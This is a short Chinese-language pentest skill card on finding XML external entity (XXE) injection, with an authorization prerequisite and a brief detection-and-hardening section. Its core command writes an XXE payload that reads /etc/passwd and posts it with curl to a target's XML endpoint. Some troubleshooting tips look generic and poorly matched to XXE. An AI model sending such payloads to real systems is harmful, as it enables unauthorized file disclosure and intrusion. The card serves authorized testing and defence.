---
title: "XXE：XML 外部实体注入"
severity: high
product: ""
versions: ""
ports: ""
keywords: "xxe,xml,外部实体注入,next-gen,appsec,xxe-detect,md,外部实体注入｜web应用安全·发现阶段｜xxe,——,发现与判定要点"
entry: "- 探测输出覆盖全部入口点，未发现处也记录『已检查』"
verified: false
sources: "HACKSEEK · next-gen/appsec/xxe-detect.md"
---

# XXE：XML 外部实体注入

> 域：Web应用安全 · 阶段：发现 · 难度：入门
> 定位：XXE：XML 外部实体注入 —— 发现与判定要点

## 目标与场景
XML 解析器加载外部实体：文件读取/SSRF/DoS 三线利用，重点是内容型解析点。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 找 XML 入口：SOAP/RSS/SVG/DOCX 上传
printf '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>' > body.xml
curl -s -H 'Content-Type: application/xml' --data @body.xml http://target/api/parse
```

## 验证方法
- 探测输出覆盖全部入口点，未发现处也记录『已检查』

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：xxe
- 用 skill_search 检索：web
- 用 skill_search 检索：检测
